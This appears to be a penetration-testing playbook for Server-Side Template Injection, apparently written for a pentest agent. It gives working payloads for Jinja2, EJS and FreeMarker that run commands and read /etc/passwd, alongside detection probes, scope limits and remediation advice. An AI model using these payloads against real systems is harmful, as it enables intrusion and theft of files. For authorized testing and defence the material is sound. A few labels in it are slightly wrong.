# SSTI (Server-Side Template Injection) Playbook

> **Playbook for detecting, testing, and exploiting Server-Side Template Injection.**
> Added: 2026-07-05

---

## Detection

### 1. Identify Template Engine

Check for common template engine syntax in responses:

| Engine | Syntax | Common in |
|--------|--------|-----------|
| **Jinja2 / Twig (Python/PHP)** | `{{7*7}}` | Flask, Django, Symfony |
| **Pug / Jade (Node.js)** | `#{7*7}` | Express.js |
| **EJS (Node.js)** | `<%= 7*7 %>` | Express.js |
| **Handlebars (Node.js)** | `{{7*7}}` | Express.js |
| **FreeMarker (Java)** | `${7*7}` | Spring Boot |
| **Velocity (Java)** | `$7*7` | Spring Boot |
| **Thymeleaf (Java)** | `[[${7*7}]]` | Spring Boot |

### 2. Blind Detection

Inject template syntax into every user-controlled input (names, addresses, reviews, order quantities, search terms):

```bash
# Mathematical test (49 = 7*7)
curl -X POST http://<target>/api/Users \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.com","username":"{{7*7}}","password":"test123"}'

# String concat test
curl -X POST http://<target>/api/Feedbacks \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <token>" \
  -d '{"comment":"{{7*7}}","rating":5}'
```

### 3. Tool Commands

```bash
# nuclei SSTI templates
nuclei -u http://<target> -t vulnerabilities/ssti/

# tplmap detection mode only. Do not use shell/file-read features by default.
tplmap -u "http://<target>"

# Manual testing with curl
# For each input field, try: {{7*7}}, ${7*7}, #{7*7}, <%=7*7%>
```

## Exploitation

### RCE via SSTI (Jinja2/Twig)

```python
# Python reverse shell via Jinja2 SSTI
{{self.__init__.__globals__.__builtins__.__import__("os").popen("id").read()}}
```

### RCE via EJS (Node.js/Express)

```javascript
// EJS SSTI → RCE
#{global.process.mainModule.require('child_process').execSync('id')}
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

### File Read via SSTI (LFR)

```python
# Jinja2 — read arbitrary files
{{config.__class__.__init__.__globals__["os"].popen("cat /etc/passwd").read()}}
```

### EJS LFR (Node.js/Express)

```javascript
<%= include('/etc/passwd') %>
```

### FreeMarker LFR (Java)

```java
${3*3}
<#assign file= new File("/etc/passwd")>
<#assign fileContent= file?hasContent?then(file?content, "none")>
${fileContent}
```

### Blind SSTI Detection via Time Delay

```bash
# Time-based detection (sleep 5 seconds)
# Jinja2: {{config.__class__.__init__.__globals__['__builtins__']['__import__']('time').sleep(5)}}
# EJS: <%= global.process.mainModule.require('child_process').execSync('sleep 5') %>
# FreeMarker: ${sleep(5000)}
```

## Evidence to Save

Save all responses where template syntax was evaluated:

```bash
curl -s -D - "http://<target>/test?name={{7*7}}" > $ENG_DIR/evidence/exploitation/ssti/response.txt
grep -o '49' $ENG_DIR/evidence/exploitation/ssti/response.txt
```

## Stop Conditions
- Generic baseline — see `skills/pentest/references/shared-safety.md` §Generic Stop Conditions (pause on unexpected behavior, scope breach, or WAF/IDS trip).

## Blocked Actions
- Generic baseline — see `SOUL.md` §Session Continuity & Boundaries — Prohibited (destructive DB ops, exfiltration beyond PoC, persistence, lateral movement all prohibited there).

## Remediation

- Use sandboxed template engines (e.g., Jinja2 with sandbox=True)
- Never allow user input in template strings — pre-compile templates
- Input validation: disallow `{`, `}`, `<`, `%`, `$` in user-controlled template variables
- Use context-aware auto-escaping
- Disable dangerous functions like `include()`, `popen()`, `exec()` in template context
- Set filesystem access controls on template rendering directories

---
---
